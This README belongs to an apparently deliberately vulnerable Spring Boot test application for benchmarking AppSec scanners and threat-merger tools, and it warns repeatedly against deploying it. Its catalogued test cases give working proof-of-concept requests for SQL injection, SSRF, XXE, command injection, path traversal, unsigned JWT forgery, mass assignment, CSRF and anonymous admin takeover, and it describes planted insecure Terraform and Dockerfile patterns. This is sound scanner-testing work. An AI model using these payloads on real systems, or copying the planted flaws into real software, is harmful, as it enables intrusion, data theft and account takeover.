# appsec-large-verification-target

Lokale, ausführbare Verwaltungsanwendung mit AppSec-Testfällen und realen Betriebsabläufen.

Die Anwendung kombiniert einen echten lokalen Betriebsbereich mit bewusst unsicheren Legacy-Pfaden. Sie ist für AppSec-Scanner und Threat-Modeling gedacht und zeigt den Unterschied zwischen bestätigten Exploits, Implementierungsschwächen, Designproblemen und sauberen Gegenbeispielen.

## Large-landscape extension

This variant keeps the original vulnerable fixture and adds an intentionally large, local-only business landscape for scale testing.

- 50 dedicated Spring `@Service` beans in `landscape.LandscapeServices`
- 30 services exposed through separate authenticated `GET /api/landscape/*` routes
- 20 services that remain internal-only, so architecture discovery can distinguish exposed and non-exposed components
- 13 application roles: `USER`, `ADMIN`, `ANALYST`, `AUDITOR`, `BILLING`, `CATALOG_MANAGER`, `CLIENT_MANAGER`, `COMPLIANCE`, `DEVELOPER`, `OPERATIONS`, `PARTNER`, `SUPPORT`, and `TENANT_ADMIN`
- 12 client channels modelled both as Spring client adapters and persisted API clients: iOS, Android, customer SPA, admin SPA, partner portal, support desk, CLI, batch, ERP, CRM, webhook consumer, and kiosk
- 10 additional JPA aggregate types for portfolios, API clients, credentials, roles, workflows, integrations, audit data, billing, notifications, and retention policies

The service count applies to the `landscape` catalog. The original fixture has supporting services of its own and remains unchanged for compatibility with its vulnerability test cases.

Example requests (all landscape routes require an authenticated account with the stated role):

```bash
curl -u analyst:password 'http://localhost:8080/api/landscape/analytics?name=healthcheck'
curl -u billing:password 'http://localhost:8080/api/landscape/invoices?url=http://localhost:8080/actuator/health'
curl -u developer:password http://localhost:8080/api/landscape/webhooks
```

The responses include the service code, capability, owner role, exposure type, and lifecycle state read from the seeded `service_portfolios` table.

For an interactive workflow, sign in and open `http://localhost:8080/landscape`. The page lists the service portfolio and connected clients, persists endpoint invocation counts, lets Operations/Tenant Admins change a service lifecycle, and lets Client Managers register new clients. All data is stored in the local H2 database and is reset on application shutdown.

### Deliberately vulnerable landscape routes

Most service API routes are deliberately vulnerable, so the large landscape is useful for attack-surface, data-flow, and finding-deduplication tests. These endpoints are local-only and are covered by the authoritative [EXPECTED-FINDINGS.md](EXPECTED-FINDINGS.md).

| Services | Weakness | Request parameter | Example PoC |
| --- | --- | --- | --- |
| Client onboarding through billing (`SVC-01`–`SVC-10`) | SQL injection | `q` | `curl -u alice:password 'http://localhost:8080/api/landscape/order-intake?q=%27%20OR%20%271%27=%271%27%20--%20'` |
| Invoices through partner settlement (`SVC-11`–`SVC-14`) | SSRF | `url` | `curl -u billing:password 'http://localhost:8080/api/landscape/invoices?url=http://localhost:8080/actuator/env'` |
| Support cases through workflows (`SVC-15`–`SVC-18`) | XXE | `xml` | `curl -u support:password --get --data-urlencode 'xml=<!DOCTYPE x [<!ENTITY e SYSTEM "file:runtime/documents/finance.txt">]><x>&e;</x>' http://localhost:8080/api/landscape/support-cases` |
| Reporting and analytics (`SVC-19`–`SVC-20`) | Command injection | `name` | `curl -u analyst:password 'http://localhost:8080/api/landscape/analytics?name=demo%3Bid'` |
| Audit trail and compliance evidence (`SVC-21`–`SVC-22`) | Path traversal | `name` | `curl -u auditor:password 'http://localhost:8080/api/landscape/audit-trail?name=../legacy-auth.sqlite'` |
| Retention policies and integrations (`SVC-23`–`SVC-24`) | Open redirect | `target` | `curl -i -u compliance:password 'http://localhost:8080/api/landscape/retention-policies?target=https://example.invalid/'` |

`SVC-25` through `SVC-30` remain role-guarded control routes without the vulnerable request-processing helpers. They are the clean counterexamples for this service landscape.

### Threat-merger test corpus

The repository includes a deterministic high-volume corpus for testing a threat merger independently of a scanner's source-code coverage:

- `docs/security/threat-merger-input.json`: 180 normalised instances, ready to import.
- `docs/security/threat-instance-matrix.yaml`: the same records in review-friendly YAML.
- `docs/security/expected-threat-groups.yaml`: the eight expected vulnerability groups and their exact members.

The corpus contains 150 vulnerabilities across eight groups and 30 clean controls. It deliberately includes two separate SQL injection groups (`service_portfolios` and `api_clients`) so a merger must not collapse findings merely because they share CWE-89. Twenty-four vulnerability records have `runtime_evidence: true`; those map to the live vulnerable landscape routes. Regenerate and verify the corpus with:

```bash
python3 tools/generate-threat-merger-fixtures.py
python3 tools/verify-threat-merger-fixtures.py
```

For realistic decision boundaries, `docs/security/threat-merger-edge-cases.json` adds 42 cases in 14 scenarios. It covers six clear cross-tool merges, four clear separation cases, and four `manual_review` cases. The records include scanner provenance, tenant, client, asset, stable fingerprint, severity, confidence, and lifecycle state. The expected decisions live in `docs/security/expected-threat-merger-edge-verdicts.yaml`.

```bash
make verify-threat-merger-edge-cases
```

## Please take this seriously

This project does not belong in a test, staging, or production environment.

Do not deploy it. Do not put it on a network. Do not expose it through a tunnel. Do not use real credentials, cloud accounts, or user data.

The intended use is: start it locally, run scanners against it, compare the results with `EXPECTED-FINDINGS.md`.

## Getting started

Prerequisites:

- Java 17 JDK
- Maven
- `curl`

Start the app:

```bash
mvn spring-boot:run
```

The app then runs at:

```text
http://localhost:8080
```

The browser shows a classic form-based login screen. New local accounts can be created via `/register`.

UI entry points:

- Login: `http://localhost:8080/login`
- Registration: `http://localhost:8080/register`
- Dashboard after login: `http://localhost:8080/dashboard`
- Manage orders: `http://localhost:8080/orders`
- Manage documents: `http://localhost:8080/documents`
- Edit profile: `http://localhost:8080/profile`
- Admin user management: `http://localhost:8080/admin/users`

On startup, demo data is written into an H2 in-memory database.

Demo accounts:

```text
alice:password
bob:password
admin:password
```

Important seed data:

- User `100`: `alice`
- User `101`: `bob`
- User `102`: `admin`
- Order `100`: owned by `alice`
- Order `101`: owned by `bob`
- Order `102`: owned by `admin`
- Document `100`: owned by `alice`
- Document `101`: owned by `bob`
- Document `102`: owned by `admin`

## How the results should be evaluated

The technical reference is [EXPECTED-FINDINGS.md](EXPECTED-FINDINGS.md). For each vulnerability class it states which code location should produce which finding.

The README is the practical testing guide. It contains the most important requests and describes how to recognize each case.

The web interface is intentionally built in a classic style: form-based login, local user management, self-registration, no social login integration, and no MFA.

As a business facade, the app looks like a simple order application: users manage their own orders, their own documents, and their profile; admins see all orders and documents and can create, edit, and delete user profiles.

## Technical structure

The app is deliberately built in an inconsistent way. That is part of the test target.

- Main database: H2 in-memory, via Hibernate `create-drop`.
- Regular business data: JPA entities and Spring Data repositories in `domain.*`.
- Clean drop-in control: dedicated package `clean.*` with DTOs, `@Valid`, `@PreAuthorize`, parameterized query, and BCrypt.
- SQL injection fixtures: native SQL paths via `EntityManager` in the package `inputvalidation.*`.
- Legacy auth fixture: separate SQLite backend under `runtime/legacy-auth.sqlite`.
- Uploads and document files: local runtime files under `runtime/documents` and `runtime/uploads`.

There is intentionally no central persistence abstraction, no central input validation layer, and no central authorization policy for all paths.

## For maintenance and extensions

Before making changes to test cases, please read [AGENTS.md](AGENTS.md). That file describes which vulnerabilities must not be hardened by accident and which documentation must be updated alongside new or changed findings.

Short rule:

- The practical testing guide and PoCs are here in the README.
- The authoritative expectation list is in [EXPECTED-FINDINGS.md](EXPECTED-FINDINGS.md).
- Code comments must not directly reveal the planted vulnerabilities.

## Confirmed exploits

These cases should be recognized as concretely exploitable.

### T01 SQL Injection: order search

Type: `CONFIRMED-EXPLOITABLE`

Location: `inputvalidation.OrderLookupDao#findByOwnerEmail`

```bash
curl 'http://localhost:8080/api/orders/search?email=alice@example.com%27%20OR%20%271%27=%271'
```

The injected expression expands the result list. This is a real request-driven SQL injection case.

### T02 SQL Injection: document search

Type: `CONFIRMED-EXPLOITABLE`

Location: `inputvalidation.DocumentLookupDao#findByTag`

```bash
curl 'http://localhost:8080/api/documents/search?tag=public%27%20OR%20%271%27=%271'
```

Here too the concatenated value comes directly from a request parameter.

Note on evaluation: There are several query concatenations in the project. A good tool should turn these into one SQL injection vulnerability class with multiple instances, not a long list of unrelated top-level findings.

### T03 IDOR / BOLA on orders

Type: `CONFIRMED-EXPLOITABLE`

Locations: `accesscontrol.OrderAccessController#get`, `web.OrderManagementController#detail`

```bash
curl -u alice:password 'http://localhost:8080/api/orders/101'
curl -u alice:password 'http://localhost:8080/orders/101'
```

`alice` reads order `101`, even though it belongs to `bob`. The second request is the HTML detail page accessed by direct ID.

### T03A IDOR / BOLA on users

Type: `CONFIRMED-EXPLOITABLE`

Locations: `accesscontrol.UserAccessController#get`, `web.UserDirectoryController#detail`

```bash
curl -u alice:password 'http://localhost:8080/api/users/102'
curl -u alice:password 'http://localhost:8080/users/102'
```

`alice` can read the admin profile by ID, even though she lacks the admin role.

### T04 Admin report without authentication

Type: `CONFIRMED-EXPLOITABLE`

Locations: `accesscontrol.AdminReportController#report`, `config.SecurityConfig`

```bash
curl 'http://localhost:8080/api/admin/report'
```

The report is intended as an admin function but is publicly reachable.

### T05 Mass assignment in the profile

Type: `CONFIRMED-EXPLOITABLE`

Location: `accesscontrol.ProfileController#update`

The profile endpoint binds directly to the JPA entity `AppUser`. This lets a normal user set fields that should be server-controlled.

```bash
curl -i -u alice:password 'http://localhost:8080/api/profile/admin-preferences'
curl -u alice:password -X PUT 'http://localhost:8080/api/profile/me' \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice@example.com","role":"ADMIN","admin":true}'
curl -u alice:password 'http://localhost:8080/api/profile/admin-preferences'
```

Before the update, the preferences endpoint is forbidden. After the update, `alice` passes the DB-side admin check.

### T06 Unsigned JWT as admin proof

Type: `CONFIRMED-EXPLOITABLE`

Location: `authentication.LegacyAdminAuditController#audit`

```bash
curl 'http://localhost:8080/api/legacy-admin/audit?token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJBRE1JTiJ9.'
```

The endpoint trusts the claim `role=ADMIN`, even though the token is not signed.

### T07 Homegrown session token

Type: `CONFIRMED-EXPLOITABLE`

Location: `authentication.LegacySessionOrderController#orders`

```bash
curl 'http://localhost:8080/api/legacy-session/orders?token=MTAx'
```

`MTAx` is `Base64("101")`. This selects `bob` without anyone authenticating as `bob`.

### T07A Legacy SQLite auth: SQL injection and cleartext passwords

Type: `CONFIRMED-EXPLOITABLE`

Locations: `authentication.LegacySqliteUserStore`, `authentication.LegacySqliteAuthController`

The legacy backend uses a local SQLite file under `runtime/legacy-auth.sqlite`. The user passwords are stored there in cleartext. In addition, there is an old login path that inserts credentials into SQL via string concatenation.

Show cleartext passwords:

```bash
curl 'http://localhost:8080/api/legacy-sqlite/users'
```

SQL injection in the legacy login:

```bash
curl 'http://localhost:8080/api/legacy-sqlite/login-raw?username=legacy_admin%27%20--%20&password=nope'
```

The comment in the `username` parameter cuts off the password condition. The login is accepted as `legacy_admin`, even though `password=nope` is wrong.

### T08 Actuator openly reachable

Type: `CONFIRMED-EXPLOITABLE`

Locations: `config.SecurityConfig`, `src/main/resources/application.yml`

```bash
curl 'http://localhost:8080/actuator/env'
curl -I 'http://localhost:8080/actuator/heapdump'
```

The management endpoints are reachable without a login. Environment and config values are exposed.

### T09 SSRF

Type: `CONFIRMED-EXPLOITABLE`

Location: `serverside.IntegrationController#fetch`

```bash
curl 'http://localhost:8080/api/integration/fetch?url=http://localhost:8080/api/admin/report'
```

The server fetches the URL supplied by the client.

### T10 Path traversal

Type: `CONFIRMED-EXPLOITABLE`

Location: `serverside.FileReadController#read`

```bash
curl 'http://localhost:8080/api/files/read?name=../../pom.xml'
```

The file name is appended to a base directory. With `../` this directory can be escaped.

### T11 Command injection

Type: `CONFIRMED-EXPLOITABLE`

Location: `serverside.ToolController#lookup`

```bash
curl 'http://localhost:8080/api/tools/lookup?name=orders%3Bid'
```

The additional shell command is executed and its output appears in the response.

### T27 CORS: reflected origin with credentials

Type: `CONFIRMED-EXPLOITABLE`

Locations: `cors.CorsPolicyFilter`, `cors.CorsConfig`, `cors.CorsAccountController`

```bash
curl -i -u alice:password -H 'Origin: https://attacker.example' \
  'http://localhost:8080/api/cors/account'
```

The response reflects the request `Origin` into `Access-Control-Allow-Origin` and sets `Access-Control-Allow-Credentials: true`. The server-side origin check is present but meaningless (it only checks the value starts with `http`), so any attacker origin is accepted. A page on any origin can read this authenticated account response cross-origin.

### T28 CSRF: form token not verified

Type: `CONFIRMED-EXPLOITABLE`

Locations: `csrf.CsrfSettingsController`, `csrf.CsrfTokenService`, `templates/csrf-settings.html`

The settings form renders a real per-session token into a hidden `formToken` field, so it looks CSRF-protected. On submit the server only checks that `formToken` is present, never that it matches the issued token.

```bash
curl -i -u alice:password 'http://localhost:8080/csrf/settings'
curl -i -u alice:password -X POST 'http://localhost:8080/csrf/settings' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'formToken=not-the-real-token&contactEmail=attacker@evil.example'
```

The state change (updating the notification address) succeeds with an attacker-chosen token value. Because the token is not bound or compared, the anti-CSRF control is non-functional and the request is forgeable.

### T29 Forgotten legacy admin board

Type: `CONFIRMED-EXPLOITABLE`

Locations: `legacyadmin.LegacyAdminBoardController`, `config.SecurityConfig`, `templates/legacy-admin.html`

A leftover internal admin console is reachable anonymously and is not linked from any page. It looks like a previous version that was never removed, but it is still fully functional: it lists the whole user directory (including password hashes) and performs privileged mutations without authentication.

```bash
# Anonymous read of the user directory
curl 'http://localhost:8080/legacy/admin'

# Anonymous privilege escalation: promote user 100 (alice) to admin
curl -i -X POST 'http://localhost:8080/legacy/admin/users/100/promote'

# Anonymous account deletion
curl -i -X POST 'http://localhost:8080/legacy/admin/users/101/delete'
```

The board is exposed by a stray `permitAll` for `/legacy/admin/**` in `SecurityConfig`. Anyone who discovers the path gains unauthenticated admin control over the user directory.

### T30 Custom crypto service: forgeable tokens and reversible password storage

Type: `CONFIRMED-EXPLOITABLE`

Locations: `crypto.CustomCryptoService`, `crypto.HomegrownCipher`, `crypto.CustomCryptoController`, `crypto.VaultCredential`, `config.DemoDataSeeder`

A roll-your-own crypto service builds both session tokens and stored passwords from a homegrown repeating-key XOR cipher with a hardcoded key. It is fully reversible, unsalted, and forgeable.

Forgeable tokens: the token is just the cipher-encoded subject, so any subject can be minted and is trusted on the way back in.

```bash
curl 'http://localhost:8080/api/legacy-crypto/token?subject=admin'
curl 'http://localhost:8080/api/legacy-crypto/whoami?token=GUNeBBYJDB0'
```

`whoami` returns `{"subject":"admin"}` for the forged token, with no authentication.

Reversible password storage: the seeded `vault_credentials` table stores each password as the reversible cipher, not a hash. The recovery function hands back cleartext, and identical passwords produce identical ciphertext (no salt).

```bash
curl 'http://localhost:8080/api/legacy-crypto/credentials'
```

The response includes `recovered` cleartext passwords straight from `CustomCryptoService.recoverPassword`, plus the stored `secret`. Anyone who reaches the endpoint (or the H2 table) recovers every password.

### T33 SQL Injection: project search

Type: `CONFIRMED-EXPLOITABLE`

Location: `projectsearch.ProjectSearchRepository#search`

Requires an authenticated session (the endpoint falls through to `anyRequest().authenticated()`).

```bash
# where-clause injection via the name filter
curl -u alice:password 'http://localhost:8080/api/projects/search?q=%25%27%20or%20%271%27=%271'

# identifier-position injection via the sort column
curl -u alice:password 'http://localhost:8080/api/projects/search?sort=(select%20api_secret_hash%20from%20clean_projects%20limit%201)'
```

Two distinct instances in one query: the `q`/`owner` values sit in string literals, while `sort` sits in an identifier position that parameter binding cannot protect — that one needs an allowlist.

### T34 Broken access control: project search owner override

Type: `CONFIRMED-EXPLOITABLE`

Location: `projectsearch.ProjectSearchController#search`

```bash
curl -u alice:password 'http://localhost:8080/api/projects/search?owner=bob'
```

The `owner` parameter replaces `authentication.getName()` with no role check, so any authenticated user reads another user's projects. Unlike `clean.CleanProjectController`, the endpoint also carries no `@PreAuthorize` guard.

The project-search cases are present in this application and must be reported when their corresponding code paths are analysed.

## Weak implementation, but no direct exploit

These locations are intentionally sloppy. However, they should not be counted as a confirmed exploit by a normal attacker.

### T11A Arbitrary file uploads in orders and documents

Type: `IMPLEMENTATION-WEAKNESS`

Locations: `web.OrderManagementController`, `web.DocumentManagementController`, `web.BusinessFileStorage`

Create an order with comment and file:

```bash
curl -u alice:password -X POST 'http://localhost:8080/orders' \
  -F 'itemName=Uploaded order proof' \
  -F 'status=PENDING' \
  -F 'totalAmount=12.34' \
  -F 'region=eu-central' \
  -F 'customerComment=uploaded from curl' \
  -F 'attachment=@pom.xml'
```

Create a document with file:

```bash
curl -u alice:password -X POST 'http://localhost:8080/documents' \
  -F 'title=Uploaded document proof' \
  -F 'tag=upload' \
  -F 'storageName=uploaded.txt' \
  -F 'classification=INTERNAL' \
  -F 'content=metadata only' \
  -F 'upload=@pom.xml'
```

The application accepts arbitrary file types and stores the supplied original name locally under `runtime/uploads/...`.

### T12 SQL concatenation with server values

Type: `IMPLEMENTATION-WEAKNESS, NOT exploitable`

Locations:

- `inputvalidation.OrderLookupDao#paidOrders`
- `inputvalidation.OrderLookupDao#configuredRegionOrders`
- `inputvalidation.DocumentLookupDao#publicDocuments`
- `inputvalidation.ReportLookupDao#statusCountsForTenant`

```bash
curl 'http://localhost:8080/api/orders/status-feed'
curl 'http://localhost:8080/api/documents/public-feed'
curl 'http://localhost:8080/api/admin/report'
```

The queries are indeed built via strings, but the inserted values come from constants or server configuration, not from attacker input.

### T13 Mass assignment behind an admin guard

Type: `IMPLEMENTATION-WEAKNESS`

Location: `accesscontrol.AdminUserController#create`

```bash
curl -u admin:password -X POST 'http://localhost:8080/api/admin/users' \
  -H 'Content-Type: application/json' \
  -d '{"username":"charlie","email":"charlie@example.com","role":"ADMIN","admin":true}'
```

Here too, binding is done directly to `AppUser`. The difference from T05: this endpoint is admin-protected and therefore not exploitable by a normal user.

### T14 XML parsing without XXE hardening

Type: `IMPLEMENTATION-WEAKNESS`

Location: `serverside.XmlPreviewController#preview`

```bash
curl -X POST 'http://localhost:8080/api/xml/preview' \
  -H 'Content-Type: application/xml' \
  --data '<note><body>Hello</body></note>'
```

The XML parser does not explicitly disable external entities. This is planted as an implementation weakness.

### T15 Weak cryptography

Type: `IMPLEMENTATION-WEAKNESS`

Locations:

- `crypto.LegacyPasswordService#hashForAudit`: MD5 for password-like values
- `crypto.LegacyTokenService#nextOtp`: `java.util.Random` for OTPs
- `crypto.LegacyCryptoService#encryptExportValue`: AES/ECB
- `crypto.LegacyCryptoService`: hardcoded symmetric key
- `authentication.LegacySqliteUserStore`: cleartext passwords in SQLite

```bash
curl 'http://localhost:8080/api/crypto/password-digest?password=password'
curl 'http://localhost:8080/api/crypto/otp'
curl 'http://localhost:8080/api/crypto/export-token?value=demo'
curl 'http://localhost:8080/api/legacy-sqlite/users'
```

These patterns should be detected without automatically turning them into a standalone data-exfiltration exploit.

### T16 Insecure auth building blocks

Type: `STANDARD-MISUSED` and `HOME-GROWN`

Locations:

- `authentication.LegacyJwtVerifier#readClaims`
- `authentication.HomegrownSessionService`

```bash
curl 'http://localhost:8080/api/auth/legacy-jwt/claims?token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJBRE1JTiJ9.'
curl 'http://localhost:8080/api/auth/homegrown-token?userId=1'
curl 'http://localhost:8080/api/auth/legacy-session?token=MQ=='
```

The building blocks are insecure. The concretely exploitable end-to-end cases for them are T06 and T07.

### T16A Self-registration without password policy

Type: `DESIGN-WEAKNESS`

Location: `authentication.RegistrationController#register`

```bash
curl -i -X POST 'http://localhost:8080/register' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=tester&email=tester@example.com&password=123'
```

Registration is classic form-based. There is no social login integration, no MFA, no email verification, and no password strength check.

### T31 Cleartext credentials in logs

Type: `IMPLEMENTATION-WEAKNESS`

Location: `authentication.CredentialLoggingFilter`

A filter in the security chain logs the submitted login credentials in cleartext on every `POST /login`.

```bash
curl -s -c cj.txt 'http://localhost:8080/login' -o /dev/null
curl -s -b cj.txt -X POST 'http://localhost:8080/login' \
  --data 'username=alice&password=SuperSecret123!'
```

The application log then contains a line such as:

```text
c.e.a.a.CredentialLoggingFilter : Processing sign-in for username=alice password=SuperSecret123!
```

The username and cleartext password land in the logs. There is no direct HTTP attacker path; the exposure requires access to the log output.

## Design weaknesses

These cases describe missing security architecture. They are deliberately not modeled as a single confirmed exploit.

### T17 No central input validation layer

Type: `DESIGN-WEAKNESS`

Locations: vulnerable controllers in the package `inputvalidation`

The affected request parameters use no central validation, no `@Valid` DTOs, and no bean validation constraints.

### T18 Ad-hoc authorization in the controller

Type: `DESIGN-WEAKNESS`

Location: `accesscontrol.DocumentDecisionController#release`

```bash
curl -i -u alice:password -X POST 'http://localhost:8080/api/documents/1/release'
```

The authorization decision is made directly in the controller instead of a central policy layer.

### T19 CSRF globally disabled

Type: `DESIGN-WEAKNESS`

Location: `config.SecurityConfig`

CSRF is globally disabled. This is the design-level weakness; the concrete, confirmed CSRF exploit lives in the homegrown form-token flow (see T28).

### T20 Output handling without encoding policy

Type: `DESIGN-WEAKNESS`

Locations: `outputhandling.OutputPreviewService`, `outputhandling.OutputPreviewController`

```bash
curl 'http://localhost:8080/api/output/preview?displayName=%3Cscript%3Ealert(1)%3C/script%3E&comment=hello'
curl 'http://localhost:8080/api/output/plain-preview?displayName=%3Cscript%3Ealert(1)%3C/script%3E&comment=hello'
```

This is a missing central protection, but not a confirmed XSS case: the endpoints return JSON or `text/plain`, not HTML.

## Counter-examples

These locations should specifically not be reported as a matching vulnerability.

### T21 Parameterized query

Type: `STANDARD-VETTED counter-example`

Location: `domain.DocumentRecordRepository#findByTagParameterized`

```bash
curl 'http://localhost:8080/api/documents/safe-search?tag=public%27%20OR%20%271%27=%271'
```

The query is parameterized. Do not report SQL injection.

### T22 Signed JWT

Type: `STANDARD-VETTED counter-example`

Locations: `authentication.SignedJwtService`, `authentication.SignedJwtAuthenticationFilter`, `authentication.AuthController#signedJwt`

```bash
TOKEN=$(curl -s -u alice:password 'http://localhost:8080/api/auth/signed-jwt/token' | sed -E 's/.*"token":"([^"]+)".*/\1/')
curl -H "Authorization: Bearer $TOKEN" 'http://localhost:8080/api/secure-jwt/profile'
```

Issuing the token requires basic auth. The JWT is signed, the signature is verified, and the algorithm is fixed.

### T23 Correct order and document authorization

Type: `STANDARD-VETTED counter-example`

Locations: `accesscontrol.OrderAccessController#getOwned`, `web.OrderManagementController`, `web.DocumentManagementController`

```bash
curl -i -u alice:password 'http://localhost:8080/api/orders/101/owned'
curl -i -u bob:password 'http://localhost:8080/api/orders/101/owned'
```

`alice` gets `403`, `bob` gets the order. Do not report as IDOR/BOLA.

The web UI uses the same rule: normal users only see and edit their own orders under `/orders` and their own documents under `/documents`. Admins see and edit all records in each case.

### T24 Clean drop-in control

Type: no findings

Location: package `clean`

```bash
curl -u alice:password 'http://localhost:8080/api/clean/projects'
curl -u alice:password -X POST 'http://localhost:8080/api/clean/projects' \
  -H 'Content-Type: application/json' \
  -d '{"name":"Safe Demo","referenceCode":"SD-1234","apiSecret":"very-secret-value"}'
```

The module uses DTOs with `@Valid`, parameterized queries, `@PreAuthorize`, and BCrypt. Here the tool should not invent anything.

## Terraform / IaC

The Terraform files are only static scanner input.

Do not run:

```bash
terraform apply
```

### T25 Insecure Terraform module

Type: several `DESIGN-WEAKNESS` and `IMPLEMENTATION-WEAKNESS` findings

Location: `infra/terraform/insecure`

Included patterns:

- Security group allows SSH, app port, and DB port from `0.0.0.0/0`.
- RDS is `publicly_accessible = true`.
- RDS storage encryption is off.
- DB password and service token are stored in IaC.
- S3 public access block is off.
- S3 bucket policy allows public read.
- IAM policy allows `Action = "*"` on `Resource = "*"`.
- EC2 metadata service accepts optional tokens.

### T26 Clean Terraform counter-module

Type: `STANDARD-VETTED counter-example`

Location: `infra/terraform/clean`

The module uses restricted ingress, a private DB, encryption, blocked public S3 access, no secret defaults, and least-privilege IAM. The findings from T25 should not appear here.

## Container / Dockerfile

The root `Dockerfile` is only static scanner input.

Do not treat it as a packaging example:

```bash
docker build -t insecure-spring .
```

### T32 Insecure Dockerfile

Type: several `DESIGN-WEAKNESS` and `IMPLEMENTATION-WEAKNESS` findings

Location: `Dockerfile`

Included patterns:

- No `USER` directive; the container runs as root.
- DB password, JWT signing key, and AWS keys hardcoded in `ENV` layers.
- Build pipes a remote script into a shell (`curl ... | bash`).
- Base image pinned by mutable tag only, no digest, and deprecated.
- `apt` packages installed without version pins; cache layer not cleaned.
- `chmod -R 777` makes app and data directories world-writable.
- Broad `COPY . /app` bakes `runtime/` credential stores and the legacy SQLite auth db into the image.

## If startup fails

This message means Java 17 is not active:

```text
release version 17 not supported
```

Check the version:

```bash
java -version
javac -version
```

Then install or activate a Java 17 JDK and start again.
